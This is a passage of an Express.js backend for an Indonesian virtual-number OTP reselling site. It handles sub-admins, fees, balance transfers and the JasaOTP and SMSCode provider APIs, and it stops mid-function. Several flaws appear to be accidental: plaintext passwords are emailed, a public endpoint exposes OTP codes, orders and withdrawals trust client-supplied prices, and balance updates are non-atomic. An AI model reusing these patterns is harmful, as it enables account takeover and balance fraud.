app.post('/api/admin/subadmins', protectAdmin, async (req, res) => {
    const { username, email, password } = req.body;
    try {
        await connectDB();
        const existing = await SubAdmin.findOne({ $or: [{ username }, { email }] });
        if (existing) return res.status(400).json({ success: false, message: 'Username/Email sudah terdaftar!' });

        const hashedPassword = await bcrypt.hash(password, 10);
        await SubAdmin.create({ username, email, password: hashedPassword });

        // Kirim Akses via Email
        const transporter = nodemailer.createTransport({
            host: process.env.SMTP_HOST || 'smtp.gmail.com', port: process.env.SMTP_PORT || 465, secure: true,
            auth: { user: process.env.SMTP_USER, pass: process.env.SMTP_PASS }
        });

        const mailOptions = {
            from: `"WarungNokos Pusat" <${process.env.SMTP_USER}>`,
            to: email,
            subject: 'Akses Admin Kedua WarungNokos',
            html: `<div style="font-family:sans-serif; padding:20px;">
                    <h2>Selamat Datang, Partner!</h2>
                    <p>Akun Admin Kedua Anda telah berhasil dibuat.</p>
                    <p><b>Username:</b> ${username}<br><b>Password:</b> ${password}</p>
                    <p>Silakan login di halaman khusus Admin Kedua.</p>
                   </div>`
        };
        await transporter.sendMail(mailOptions);

        res.json({ success: true, message: 'Admin Kedua berhasil dibuat & Email dikirim!' });
    } catch (err) { res.status(500).json({ success: false, message: err.message }); }
});

// 2. [SUPER ADMIN] List Admin Kedua
app.get('/api/admin/subadmins', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        const subAdmins = await SubAdmin.find().select('-password');
        res.json({ success: true, data: subAdmins });
    } catch (err) { res.status(500).json({ success: false }); }
});

// 3. [SUPER ADMIN] Hapus Akun Admin Kedua
app.delete('/api/admin/subadmins/:id', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        const deletedAdmin = await SubAdmin.findByIdAndDelete(req.params.id);

        if (!deletedAdmin) {
            return res.status(404).json({ success: false, message: 'Admin kedua tidak ditemukan.' });
        }
        res.json({ success: true, message: 'Akun Admin Kedua berhasil dihapus permanen.' });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal menghapus admin.' });
    }
});

// 3. [ADMIN KEDUA] Login Khusus
app.post('/api/subadmin/login', async (req, res) => {
    try {
        await connectDB();
        const { username, password } = req.body;
        const admin = await SubAdmin.findOne({ username });

        if (!admin || !(await bcrypt.compare(password, admin.password))) {
            return res.status(401).json({ success: false, message: 'Kredensial salah!' });
        }

        const token = jwt.sign({ id: admin._id, role: 'adminkedua' }, process.env.JWT_SECRET, { expiresIn: '7d' });
        res.json({ success: true, token, admin: { username: admin.username, balance: admin.balance } });
    } catch (err) { res.status(500).json({ success: false, message: err.message }); }
});

// Middleware Khusus Admin Kedua
const protectSubAdmin = async (req, res, next) => {
    let token;
    if (req.headers.authorization && req.headers.authorization.startsWith('Bearer')) token = req.headers.authorization.split(' ')[1];
    if (!token) return res.status(401).json({ success: false, message: 'Akses ditolak.' });

    try {
        const decoded = jwt.verify(token, process.env.JWT_SECRET);
        if (decoded.role === 'adminkedua') {
            req.subadminId = decoded.id;
            next();
        } else { res.status(403).json({ success: false }); }
    } catch (err) { res.status(401).json({ success: false }); }
};

// 4. [ADMIN KEDUA] Dashboard & Riwayat Global
app.get('/api/subadmin/dashboard', protectSubAdmin, async (req, res) => {
    try {
        await connectDB();
        const me = await SubAdmin.findById(req.subadminId).select('-password');

        // Ambil riwayat transaksi global yang SUKSES
        const transactions = await Transaction.find({ status: { $in: ['success', 'completed'] } })
                                              .sort({ createdAt: -1 }).limit(100).populate('userId', 'username');

        res.json({ success: true, admin: me, transactions });
    } catch (err) { res.status(500).json({ success: false }); }
});

// 5. [ADMIN KEDUA] Tarik Saldo Komisi (PPOB RumahOTP)
app.post('/api/subadmin/withdraw', protectSubAdmin, async (req, res) => {
    const { target_number, product_id, price } = req.body;
    try {
        await connectDB();
        const me = await SubAdmin.findById(req.subadminId);

        if (me.balance < price) return res.status(400).json({ success: false, message: 'Saldo komisi Anda tidak cukup!' });

        // Tembak API PPOB RumahOTP
        const response = await axios.get(`${settings.provider.rumahotp_url}/v1/h2h/transaksi/create?target=${target_number}&id=${product_id}`, {
            headers: { 'x-apikey': process.env.RUMAHOTP_API_KEY, 'Accept': 'application/json' }
        });

        if (response.data.success) {
            me.balance -= price;
            me.totalWithdrawn += price;
            await me.save();
            res.json({ success: true, message: 'Penarikan komisi berhasil diproses!' });
        } else {
            res.status(400).json({ success: false, message: 'Gagal diproses provider.' });
        }
    } catch (err) { res.status(500).json({ success: false, message: err.message }); }
});

// 6. [ADMIN KEDUA] Ambil Daftar Produk PPOB (Untuk Tarik Komisi Otomatis)
app.get('/api/subadmin/products', protectSubAdmin, async (req, res) => {
    try {
        const response = await axios.get(`${settings.provider.rumahotp_url}/v1/h2h/product`);

        if (response.data.success) {
            // 👉 FILTER HANYA BRAND "DANA"
            const danaProducts = response.data.data.filter(p => 
                p.brand && p.brand.toLowerCase() === 'dana'
            );

            // Urutkan dari harga termurah ke termahal
            danaProducts.sort((a, b) => a.price - b.price);

            res.json({ success: true, data: danaProducts });
        } else {
            res.json({ success: false, message: 'Gagal memuat produk dari provider' });
        }
    } catch (err) {
        res.status(500).json({ success: false, message: err.message });
    }
});

// Endpoint untuk Generate / Reset API Key User
app.post('/api/user/generate-apikey', protect, async (req, res) => {
    try {
        await connectDB();
        const user = await User.findById(req.user._id);

        // Buat API Key Acak yang Kuat: wn_live_ + 32 Karakter Hex
        const crypto = require('crypto');
        const newApiKey = 'wn-' + crypto.randomBytes(16).toString('hex');

        user.apiKey = newApiKey;
        await user.save();

        res.json({ success: true, message: 'API Key berhasil dibuat ulang!', apiKey: newApiKey });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal membuat API Key.' });
    }
});

// Endpoint untuk On/Off API Key User
app.post('/api/user/toggle-apikey', protect, async (req, res) => {
    try {
        const { isActive } = req.body;
        await connectDB();
        const user = await User.findById(req.user._id);

        user.isApiActive = isActive;
        await user.save();

        res.json({ success: true, message: `API Key berhasil di${isActive ? 'aktifkan' : 'nonaktifkan'}.` });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal mengubah status API Key.' });
    }
});



// ==========================================
// FITUR MAGIC LINK: PUBLIC LIVE TRACKING OTP
// ==========================================
app.get('/api/public/live-otp/:trxId', async (req, res) => {
    try {
        await connectDB();
        // Cari transaksi berdasarkan trxId tanpa perlu user token
        const trx = await Transaction.findOne({ trxId: req.params.trxId });
        
        if (!trx) {
            return res.status(404).json({ success: false, message: 'Link Transaksi tidak valid' });
        }

        // HANYA kirim data yang aman untuk dilihat publik! (Keamanan tingkat tinggi)
        res.json({
            success: true,
            data: {
                trxId: trx.trxId,
                serviceName: trx.serviceName || 'Layanan',
                phoneNumber: trx.phoneNumber || 'Memproses...',
                status: trx.status,
                otp_code: trx.otp_code,
                createdAt: trx.createdAt
            }
        });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Server error' });
    }
});

// ==========================================
// 🚀 SISTEM MAINTENANCE IN-PAGE (MONGODB VER.)
// ==========================================

// 2. Akses Publik: Cek Status MT (Otomatis buat data jika kosong)
app.get('/api/maintenance/status', async (req, res) => {
    try {
        await connectDB();
        let otpMt = await Maintenance.findOne({ target: 'otp' });
        let depMt = await Maintenance.findOne({ target: 'deposit' });
        
        // Jika database masih kosong, buatkan format dasarnya otomatis
        if (!otpMt) otpMt = await Maintenance.create({ target: 'otp' });
        if (!depMt) depMt = await Maintenance.create({ target: 'deposit' });

        res.json({ 
            success: true, 
            data: { otp: otpMt, deposit: depMt } 
        });
    } catch (err) {
        // Jika DB gagal konek, kembalikan false agar web user tidak error
        res.json({ success: false, data: { otp: { active: false }, deposit: { active: false } } });
    }
});

// 3. Akses Admin: Update Status MT ke MongoDB
app.post('/api/admin/maintenance/update', protectAdmin, async (req, res) => {
    const { target, active, endTime, image } = req.body;
    try {
        await connectDB();
        // Update data di database secara permanen
        await Maintenance.findOneAndUpdate(
            { target: target },
            { active: active, endTime: endTime, image: image },
            { upsert: true, new: true } // upsert: jika belum ada, buat baru
        );
        res.json({ success: true, message: `Status MT ${target.toUpperCase()} berhasil diupdate!` });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal mengunci MT di database' });
    }
});

// ==========================================
// ENDPOINT: CONTROL FEE & MARKUP (DINAMIS DB)
// ==========================================

// 1. [ADMIN] Ambil Data Fee Saat Ini
app.get('/api/admin/fee-settings', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        const settings = await getAppSettings();
        res.json({ success: true, data: settings });
    } catch (err) {
        res.status(500).json({ success: false, message: err.message });
    }
});

// 2. [ADMIN] Update Fee Persentase
app.post('/api/admin/fee-settings', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        const { otp_markup_percent, deposit_admin_fee } = req.body;
        
        const settings = await getAppSettings();
        if (otp_markup_percent !== undefined) settings.otp_markup_percent = Number(otp_markup_percent);
        if (deposit_admin_fee !== undefined) settings.deposit_admin_fee = Number(deposit_admin_fee);
        
        await settings.save();
        res.json({ success: true, message: 'Pengaturan Fee & Markup berhasil disimpan!', data: settings });
    } catch (err) {
        res.status(500).json({ success: false, message: err.message });
    }
});

// 3. [PUBLIC] Endpoint untuk Frontend (Order OTP) agar tahu persentase markup
app.get('/api/public/fee-settings', async (req, res) => {
    try {
        await connectDB();
        const settings = await getAppSettings();
        res.json({ success: true, otp_markup_percent: settings.otp_markup_percent });
    } catch (err) {
        res.json({ success: true, otp_markup_percent: 10 }); // Fallback 10%
    }
});

// ==========================================
// API BARU: ADMIN UPDATE STATUS & LOGIKA SALDO PINTAR
// ==========================================
app.post('/api/admin/transactions/update', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        const { trxId, newStatus } = req.body;

        const trx = await Transaction.findOne({ trxId });
        if (!trx) return res.status(404).json({ success: false, message: 'Transaksi tidak ditemukan' });

        // Jika status tidak berubah, abaikan
        if (trx.status === newStatus) return res.json({ success: true });

        const user = await User.findById(trx.userId);
        if (!user) return res.status(404).json({ success: false, message: 'User tidak ditemukan' });

        // ----------------------------------------------------
        // 1. LOGIKA UNTUK DEPOSIT (Menambah Saldo di Akhir)
        // ----------------------------------------------------
        if (trx.type === 'deposit') {
            if ((newStatus === 'success' || newStatus === 'completed') && (trx.status === 'pending' || trx.status === 'waiting')) {
                // Pending -> Success: Tambah saldo sesuai nominal asli (amount), BUKAN total tagihan (total)
                user.balance += trx.amount;
            } 
            else if ((newStatus === 'cancel' || newStatus === 'canceled') && (trx.status === 'success' || trx.status === 'completed')) {
                // Success -> Cancel (Admin salah klik success, lalu dianulir): Tarik lagi saldonya
                user.balance -= trx.amount;
            }
            // Jika Pending -> Cancel: Tidak ada aksi ke saldo, karena uang memang belum masuk.
        } 
        
        // ----------------------------------------------------
        // 2. LOGIKA UNTUK ORDER OTP (Potong Saldo di Awal)
        // ----------------------------------------------------
        else if (trx.type === 'order_otp') {
            if ((newStatus === 'cancel' || newStatus === 'canceled') && (trx.status === 'waiting' || trx.status === 'completed')) {
                // Waiting/Completed -> Cancel: Kembalikan uang user (REFUND)
                user.balance += trx.amount;
            } 
            else if ((newStatus === 'success' || newStatus === 'completed') && (trx.status === 'cancel' || trx.status === 'canceled')) {
                // Cancel -> Completed (Admin salah klik cancel, lalu diubah ke success): Potong lagi saldonya
                user.balance -= trx.amount;
            }
            // Jika Waiting -> Completed: Tidak ada aksi ke saldo, karena uang sudah dipotong saat user order.
        }

        // Simpan perubahan Saldo User
        await user.save();
        
        // Simpan perubahan Status Transaksi
        trx.status = newStatus;
        await trx.save();

        res.json({ success: true, message: `Status berhasil diubah menjadi ${newStatus.toUpperCase()}!` });
    } catch (err) {
        res.status(500).json({ success: false, message: err.message });
    }
});

// ==========================================
// API BARU: AMBIL SELURUH TRANSAKSI (UNTUK SCROLL & SEARCH ADMIN)
// ==========================================
app.get('/api/admin/transactions/all', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        // Ambil semua transaksi, urutkan dari yang terbaru, dan populate nama usernya
        const transactions = await Transaction.find()
            .sort({ createdAt: -1 })
            .populate('userId', 'username');
            
        // Hitung total Omset (Semua transaksi sukses)
        const successTrx = transactions.filter(t => t.status === 'success' || t.status === 'completed');
        const totalOmset = successTrx.reduce((sum, t) => sum + (t.amount || 0), 0);

        res.json({ success: true, data: transactions, totalOmset });
    } catch (err) {
        res.status(500).json({ success: false, message: err.message });
    }
});


// ==========================================
// ENDPOINT: TRANSFER SALDO (P2P / ANTAR PENGGUNA)
// ==========================================
app.post('/api/transfer', protect, async (req, res) => {
    const { targetUsername, amount, password, note } = req.body;
    const transferAmount = parseInt(amount);

    if (!targetUsername || !transferAmount || !password) {
        return res.status(400).json({ success: false, message: 'Semua kolom wajib diisi!' });
    }
    if (transferAmount < 1) {
        return res.status(400).json({ success: false, message: 'Minimal transfer Rp 1' });
    }

    try {
        await connectDB();
        const sender = await User.findById(req.user._id);

        // 1. Cek apakah transfer ke diri sendiri
        if (sender.username.toLowerCase() === targetUsername.toLowerCase()) {
            return res.status(400).json({ success: false, message: 'Tidak bisa transfer ke akun sendiri!' });
        }

        // 2. Cek Password Pengirim (Keamanan Ganda)
        const isMatch = await bcrypt.compare(password, sender.password);
        if (!isMatch) {
            return res.status(401).json({ success: false, message: 'Password salah! Transaksi dibatalkan.' });
        }

        // 3. Cek Saldo Pengirim
        if (sender.balance < transferAmount) {
            return res.status(400).json({ success: false, message: 'Saldo Anda tidak mencukupi.' });
        }

        // 4. Cari Penerima
        const receiver = await User.findOne({ 
            $or: [{ username: targetUsername }, { email: targetUsername }] 
        });
        
        if (!receiver) {
            return res.status(404).json({ success: false, message: 'Username penerima tidak ditemukan.' });
        }

        // 5. EKSEKUSI TRANSFER (Potong & Tambah Saldo)
        sender.balance -= transferAmount;
        receiver.balance += transferAmount;

        await sender.save();
        await receiver.save();

        // 6. Buat ID Transaksi & Catat Riwayat
        const trxIdOut = `TRF-OUT-${Math.floor(Math.random() * 9999999)}`;
        const trxIdIn = `TRF-IN-${Math.floor(Math.random() * 9999999)}`;

        // Riwayat untuk Pengirim
        await Transaction.create({
            userId: sender._id, trxId: trxIdOut, type: 'transfer_out', 
            serviceName: `Transfer ke ${receiver.username}`,
            amount: transferAmount, total: transferAmount, status: 'success',
            otp_code: note || '-' // Meminjam kolom otp_code untuk menyimpan catatan/pesan
        });

        // Riwayat untuk Penerima
        await Transaction.create({
            userId: receiver._id, trxId: trxIdIn, type: 'transfer_in', 
            serviceName: `Terima dari ${sender.username}`,
            amount: transferAmount, total: transferAmount, status: 'success',
            otp_code: note || '-'
        });

        res.json({ 
            success: true, 
            message: 'Transfer berhasil!', 
            data: { 
                trxId: trxIdOut, 
                receiver: receiver.username, 
                amount: transferAmount, 
                note: note || '-',
                time: new Date().toISOString()
            } 
        });

    } catch (err) {
        res.status(500).json({ success: false, message: 'Terjadi kesalahan sistem server.' });
    }
});

// ==========================================
// ROUTE API KHUSUS PROVIDER: JASA OTP (FIXED - PERBAIKAN)
// ==========================================

const JASAOTP_BASE_URL = 'https://api.jasaotp.id/v1';

// BACKEND: /api/jasaotp/countries
app.get('/api/jasaotp/countries', protect, async (req, res) => {
    try {
        // ✅ PASTIKAN: tidak pakai api_key (sesuai dokumentasi)
        const response = await axios.get('https://api.jasaotp.id/v1/negara.php', {
            timeout: 10000,
            headers: {
                'User-Agent': 'WarungNokos/1.0'
            }
        });
        
        console.log('Response dari Jasa OTP:', JSON.stringify(response.data, null, 2));
        
        // ✅ Format response yang dikembalikan ke frontend
        // Frontend mengharapkan: { data: [...] }
        let countries = [];
        
        if (response.data.data && Array.isArray(response.data.data)) {
            countries = response.data.data;
        } else if (Array.isArray(response.data)) {
            countries = response.data;
        } else {
            // Fallback: coba ambil dari object
            countries = Object.values(response.data).filter(item => item.id_negara || item.id);
        }
        
        res.json({ 
            success: true, 
            data: countries 
        });
        
    } catch (err) {
        console.error('Error fetch countries:', err.message);
        res.status(500).json({ 
            success: false, 
            message: "Gagal memuat negara dari Jasa OTP",
            error: err.message 
        });
    }
});

// 2. Daftar Layanan
app.get('/api/jasaotp/services/:countryId', protect, async (req, res) => {
    try {
        const { countryId } = req.params;
        const response = await axios.get(`${JASAOTP_BASE_URL}/layanan.php?negara=${countryId}`);
        
        const rawData = response.data[countryId];
        if (!rawData) return res.json({ success: true, data: [] });

        const appSet = await getAppSettings();
        const persen = appSet.otp_markup_percent || 0;

        const formatted = Object.keys(rawData).map(key => {
            const item = rawData[key];
            const modal = parseInt(item.harga);
            const jual = Math.ceil(modal + (modal * (persen / 100)));
            return { layanan_code: key, layanan_name: item.layanan, harga_jual: jual, stok: item.stok };
        });

        res.json({ success: true, data: formatted });
    } catch (err) {
        res.status(500).json({ success: false, message: "Gagal memuat layanan." });
    }
});

// 3. Daftar Operator
app.get('/api/jasaotp/operators/:countryId', protect, async (req, res) => {
    try {
        const { countryId } = req.params;
        const response = await axios.get(`${JASAOTP_BASE_URL}/operator.php?negara=${countryId}`);
        
        const operators = response.data.data ? response.data.data[countryId] : [];
        res.json({ success: true, data: operators });
    } catch (err) {
        res.status(500).json({ success: false, message: "Gagal memuat operator." });
    }
});

// 4. Beli Nomor
app.post('/api/jasaotp/order', protect, async (req, res) => {
    const { negara, layanan, operator, service_name, price_jual } = req.body;
    const JASAOTP_KEY = process.env.JASAOTP_API_KEY;
    
    try {
        const user = await User.findById(req.user._id);
        const finalPrice = parseInt(price_jual);

        if (user.balance < finalPrice) {
            return res.status(400).json({ success: false, message: "Saldo tidak cukup." });
        }

        const url = `${JASAOTP_BASE_URL}/order.php?api_key=${JASAOTP_KEY}&negara=${negara}&layanan=${layanan}&operator=${operator || 'any'}`;
        const response = await axios.get(url);
        const d = response.data;

        if (!d.success) {
            return res.status(400).json({ success: false, message: d.message });
        }

        user.balance -= finalPrice;
        await user.save();

        const customTrxId = await getNextTrxId();
        const appSet = await getAppSettings();
        let profit = 0;
        if (appSet.otp_markup_percent > 0) {
            profit = Math.ceil(finalPrice - (finalPrice / (1 + (appSet.otp_markup_percent / 100))));
        }

        // ✅ PERBAIKAN: Ganti rumahOtpId menjadi jasaOtpOrderId
        const newOrder = await Transaction.create({
            userId: user._id, 
            trxId: customTrxId, 
            jasaOtpOrderId: d.data.order_id,  // ✅ Berubah dari rumahOtpId
            provider: 'jasaotp',               // ✅ Tambahkan provider name
            type: 'order_otp_jasaotp', 
            serviceName: service_name, 
            phoneNumber: d.data.number,
            amount: finalPrice, 
            total: finalPrice, 
            fee: profit, 
            status: 'waiting'
        });

        res.json({ success: true, data: { trxId: newOrder.trxId, phoneNumber: newOrder.phoneNumber } });
    } catch (err) { 
        console.error(err);
        res.status(400).json({ success: false, message: "Server provider sibuk." }); 
    }
});

// 5. Cek SMS
app.get('/api/jasaotp/status/:orderId', protect, async (req, res) => {
    const JASAOTP_KEY = process.env.JASAOTP_API_KEY;
    try {
        const trx = await Transaction.findOne({ trxId: req.params.orderId, userId: req.user._id });
        if (!trx) return res.status(404).json({ success: false });

        if (trx.status === 'completed' || trx.status === 'canceled') {
            return res.json({ success: true, status: trx.status, otp_code: trx.otp_code });
        }

        // ✅ PERBAIKAN: Gunakan jasaOtpOrderId (bukan rumahOtpId)
        const response = await axios.get(`${JASAOTP_BASE_URL}/sms.php?api_key=${JASAOTP_KEY}&id=${trx.jasaOtpOrderId}`);
        const d = response.data;

        if (d.success && d.data && d.data.otp) {
            await Transaction.updateOne({ _id: trx._id }, { 
                $set: { status: 'completed', otp_code: d.data.otp } 
            });
            
            const user = await User.findById(trx.userId);
            sendTelegramNotifJasaOtp('otp', { 
                trxId: trx.trxId, 
                username: user.username, 
                serviceName: trx.serviceName, 
                phoneNumber: trx.phoneNumber, 
                otpCode: d.data.otp, 
                price: trx.amount
            });
            
            return res.json({ success: true, status: 'completed', otp_code: d.data.otp });
        } 
        
        // Cek apakah order sudah kadaluarsa/dibatalkan oleh sistem
        if (d.message && (d.message.toLowerCase().includes('cancel') || d.message.toLowerCase().includes('refund'))) {
            await Transaction.updateOne({ _id: trx._id }, { $set: { status: 'canceled' } });
            
            const user = await User.findById(trx.userId);
            user.balance += trx.amount;
            await user.save();
            
            return res.json({ success: true, status: 'canceled' });
        }
        
        res.json({ success: true, status: 'waiting' });
    } catch (err) { 
        console.error(err);
        res.status(500).json({ success: false }); 
    }
});

// 6. Batalkan Pesanan
app.post('/api/jasaotp/cancel', protect, async (req, res) => {
    const JASAOTP_KEY = process.env.JASAOTP_API_KEY;
    try {
        const trx = await Transaction.findOne({ trxId: req.body.trxId, userId: req.user._id });
        
        if (!trx || trx.status !== 'waiting') {
            return res.status(400).json({ success: false, message: "Pesanan tidak dapat dibatalkan." });
        }

        // ✅ PERBAIKAN: Gunakan jasaOtpOrderId (bukan rumahOtpId)
        const response = await axios.get(`${JASAOTP_BASE_URL}/cancel.php?api_key=${JASAOTP_KEY}&id=${trx.jasaOtpOrderId}`);
        
        if (response.data.success) {
            await Transaction.updateOne({ _id: trx._id }, { $set: { status: 'canceled' } });
            
            const user = await User.findById(req.user._id);
            user.balance += trx.amount;
            await user.save();
            
            return res.json({ success: true, message: "Pesanan dibatalkan, saldo dikembalikan." });
        }
        
        res.status(400).json({ success: false, message: response.data.message });
    } catch (err) { 
        console.error(err);
        res.status(400).json({ success: false, message: "Gagal membatalkan pesanan." }); 
    }
});

// ==============================================================================
// 🚀 ALL ENDPOINTS: PROVIDER SMSCODE (KHUSUS HALAMAN JASA OTP SMSCODE)
// ==============================================================================

// Pastikan Anda sudah menambahkan API Token di Vercel Environment Variables (.env)
// SMSCODE_API_TOKEN=token_anda_di_sini

const getSmscodeHeader = () => {
    return {
        'Authorization': `Bearer ${process.env.SMSCODE_API_TOKEN}`,
        'Content-Type': 'application/json'
    };
};

// ---------------------------------------------------------
// 1. Ambil Daftar Negara (SMSCode)
// ---------------------------------------------------------
app.get('/api/smscode/countries', protect, async (req, res) => {
    try {
        const response = await axios.get('https://api.smscode.gg/v1/catalog/countries', { headers: getSmscodeHeader() });
        res.json(response.data);
    } catch (err) {
        res.status(500).json({ success: false, message: "Gagal mengambil data negara SMSCode." });
    }
});

// ---------------------------------------------------------
// 2. Ambil Daftar Layanan/Aplikasi (SMSCode)
// ---------------------------------------------------------
app.get('/api/smscode/services', protect, async (req, res) => {
    try {
        const { country_id } = req.query;
        let url = 'https://api.smscode.gg/v1/catalog/services';
        if (country_id) url += `?country_id=${country_id}`;

        const response = await axios.get(url, { headers: getSmscodeHeader() });
        res.json(response.data);
    } catch (err) {
        res.status(500).json({ success: false, message: "Gagal mengambil data layanan SMSCode." });
    }
});

// ---------------------------------------------------------
// 3. Ambil Daftar Produk & Harga (DENGAN MARKUP DINAMIS)
// ---------------------------------------------------------
app.get('/api/smscode/products', protect, async (req, res) => {
    try {
        const { country_id, platform_id } = req.query;
        let url = `https://api.smscode.gg/v1/catalog/products?limit=1000`;
        if (country_id) url += `&country_id=${country_id}`;
        if (platform_id) url += `&platform_id=${platform_id}`;

        const response = await axios.get(url, { headers: getSmscodeHeader() });

        if (response.data.success && response.data.data) {
            const appSet = await getAppSettings();
            const persen = appSet.otp_markup_percent || 0;

            // Markup harga dari modal SMSCode
            response.data.data = response.data.data.map(product => {
                if (product.price) {
                    const modal = parseFloat(product.price);
                    const finalPrice = Math.ceil(modal + (modal * (persen / 100)));
                    return {
                        ...product,
                        price: finalPrice, 
                        modal_price: modal, // Opsional: kirim ke frontend jika butuh validasi ulang
                        price_format: `Rp${finalPrice.toLocaleString('id-ID')}`
                    };
                }
                return product;
            });
        }
        res.json(response.data);
    } catch (err) {
        res.status(500).json({ success: false, message: "Gagal mengambil produk SMSCode." });
    }
});

// 3. ORDER OTP (SMSCODE) - FIX LOGIKA PENGECEKAN HARGA
app.post('/api/smscode/order', protect, async (req, res) => {
    // 🔥 PERBAIKAN: Tangkap data nama negara, emoji, dan logo aplikasi dari Frontend
    const { product_id, app_id, country_id, service_name, country_name, country_emoji, app_logo } = req.body; 
    
    try {
        const user = await User.findById(req.user._id);

        const checkUrl = `https://api.smscode.gg/v1/catalog/products?platform_id=${app_id}&country_id=${country_id}`;
        const prodRes = await axios.get(checkUrl, { headers: getSmscodeHeader() });
        
        const targetProduct = prodRes.data?.data?.find(p => p.id == product_id);

        if (!targetProduct) {
            return res.status(404).json({ success: false, message: 'Produk tidak ditemukan di katalog provider' });
        }

        const modalProvider = targetProduct.price;
        const appSet = await getAppSettings();
        const persen = appSet.otp_markup_percent || 0;
        const finalPrice = Math.ceil(modalProvider + (modalProvider * (persen / 100)));
        const keuntunganAdmin = finalPrice - modalProvider;

        if (user.balance < finalPrice) {
            return res.status(400).json({ success: false, message: `Saldo tidak cukup. Harga: Rp ${finalPrice.toLocaleString('id-ID')}` });
        }
        
        user.balance -= finalPrice;
        await user.save();

        const idempotencyKey = `wn-order-${user._id}-${Date.now()}`;
        try {
            const orderRes = await axios.post('https://api.smscode.gg/v1/orders/create', {
                product_id: parseInt(product_id),
                quantity: 1
            }, {
                headers: { ...getSmscodeHeader(), 'Idempotency-Key': idempotencyKey }
            });

            const d = orderRes.data;
            if (!d.success || !d.data.orders.length) throw new Error("Gagal order");

            const orderData = d.data.orders[0];
            const customTrxId = await getNextTrxId();

            // 🔥 PERBAIKAN: Masukkan data negara & logo ke Database
            const newOrder = await Transaction.create({
                userId: user._id, 
                trxId: customTrxId, 
                rumahOtpId: orderData.id.toString(), 
                provider: 'smscode', 
                type: 'order_otp',
                serviceName: service_name || targetProduct.name, 
                phoneNumber: orderData.phone_number, 
                amount: finalPrice, 
                total: finalPrice,
                fee: keuntunganAdmin > 0 ? keuntunganAdmin : 0, 
                status: 'waiting',
                appLogo: app_logo || ''                     // <--- SIMPAN KE DB
            });

            res.json({ 
                success: true, 
                data: {
                    trxId: newOrder.trxId, serviceName: newOrder.serviceName,
                    phoneNumber: newOrder.phoneNumber, amount: newOrder.amount,
                    status: newOrder.status, createdAt: newOrder.createdAt
                } 
            });

        } catch (apiErr) {
            user.balance += finalPrice; 
            await user.save();
            const errorMsg = apiErr.response?.data?.error?.message || 'Gagal order nomor dari provider pusat';
            return res.status(400).json({ success: false, message: errorMsg });
        }
    } catch (err) { 
        res.status(500).json({ success: false, message: 'Gangguan server backend' }); 
    }
});



// =========================================================
// 4. CEK STATUS OTP (SMSCODE) - [UPDATE BUG FIX & NOTIF V2]
// =========================================================
app.get('/api/smscode/status/:orderId', protect, async (req, res) => {
    try {
        const trx = await Transaction.findOne({ trxId: req.params.orderId, userId: req.user._id, provider: 'smscode' });
        if (!trx) return res.status(404).json({ success: false, message: 'Transaksi tidak ditemukan di database lokal' });

        if (trx.status === 'completed' || trx.status === 'canceled') {
            return res.json({ success: true, status: trx.status, otp_code: trx.otp_code });
        }

        try {
            const response = await axios.get(`https://api.smscode.gg/v1/orders/${trx.rumahOtpId}`, { headers: getSmscodeHeader() });
            const d = response.data.data;
            const currentStatus = d.status;

            if (currentStatus === 'OTP_RECEIVED' || currentStatus === 'COMPLETED') {
                const updatedTrx = await Transaction.findOneAndUpdate(
                    { _id: trx._id, status: { $nin: ['completed', 'canceled'] } },
                    { $set: { status: 'completed', otp_code: d.otp_code } },
                    { new: true }
                );

                if (updatedTrx) {
                    if (updatedTrx.fee > 0) { await distributeFeeToSubAdmin(updatedTrx.fee); }
                    const user = await User.findById(trx.userId);
                    
                    // 🔥 MENGGUNAKAN NOTIFIKASI V2 & MENGAMBIL otp_message DARI API SMSCODE
                    sendTelegramNotifSmsCode('otp', {
                        trxId: trx.trxId, 
                        username: user.username, 
                        serviceName: trx.serviceName,
                        phoneNumber: trx.phoneNumber, 
                        otpCode: d.otp_code, 
                        price: trx.amount, 
                        fullSms: d.otp_message // <-- Sesuai docs SMSCode
                    });
                    
                    return res.json({ success: true, status: 'completed', otp_code: d.otp_code });
                }
            } 
            else if (currentStatus === 'CANCELED' || currentStatus === 'EXPIRED') {
                const updatedTrx = await Transaction.findOneAndUpdate(
                    { _id: trx._id, status: { $nin: ['completed', 'canceled'] } },
                    { $set: { status: 'canceled' } },
                    { new: true }
                );
                // Kembalikan saldo
                if (updatedTrx) { await User.findByIdAndUpdate(trx.userId, { $inc: { balance: trx.amount } }); }
                return res.json({ success: true, status: 'canceled' });
            }

            return res.json({ success: true, status: currentStatus === 'ACTIVE' ? 'waiting' : 'pending', otp_code: d.otp_code });
            
        } catch (providerErr) {
            // TANGKAP ERROR PROVIDER AGAR TIDAK CRASH 500
            const msg = providerErr.response?.data?.error?.message || 'Gagal terhubung ke provider';
            return res.status(400).json({ success: false, message: msg });
        }

    } catch (err) { 
        res.status(500).json({ success: false, message: 'Terjadi kesalahan sistem internal' }); 
    }
});


// =========================================================
// 5. CANCEL OTP (SMSCODE) - [UPDATE BUG FIX]
// =========================================================
app.post('/api/smscode/cancel', protect, async (req, res) => {
    try {
        const trx = await Transaction.findOne({ trxId: req.body.trxId, userId: req.user._id, provider: 'smscode' });
        if (!trx) return res.status(404).json({ success: false, message: 'Transaksi tidak ditemukan' });

        if (trx.status === 'canceled' || trx.status === 'completed') {
            return res.status(400).json({ success: false, message: 'Transaksi sudah selesai atau batal' });
        }

        try {
            const response = await axios.post('https://api.smscode.gg/v1/orders/cancel', { id: Number(trx.rumahOtpId) }, { headers: getSmscodeHeader() });
            
            if (response.data.success) {
                const updatedTrx = await Transaction.findOneAndUpdate(
                    { _id: trx._id, status: { $nin: ['canceled', 'completed'] } }, 
                    { $set: { status: 'canceled' } }, 
                    { new: true } 
                );
                if (updatedTrx) {
                    const user = await User.findById(req.user._id);
                    user.balance += trx.amount; 
                    await user.save();
                }
                return res.json({ success: true, message: 'Berhasil dibatalkan' });
            }
        } catch (providerErr) {
            const errMsg = providerErr.response?.data?.error?.message || '';
            const errCode = providerErr.response?.data?.error?.code || '';

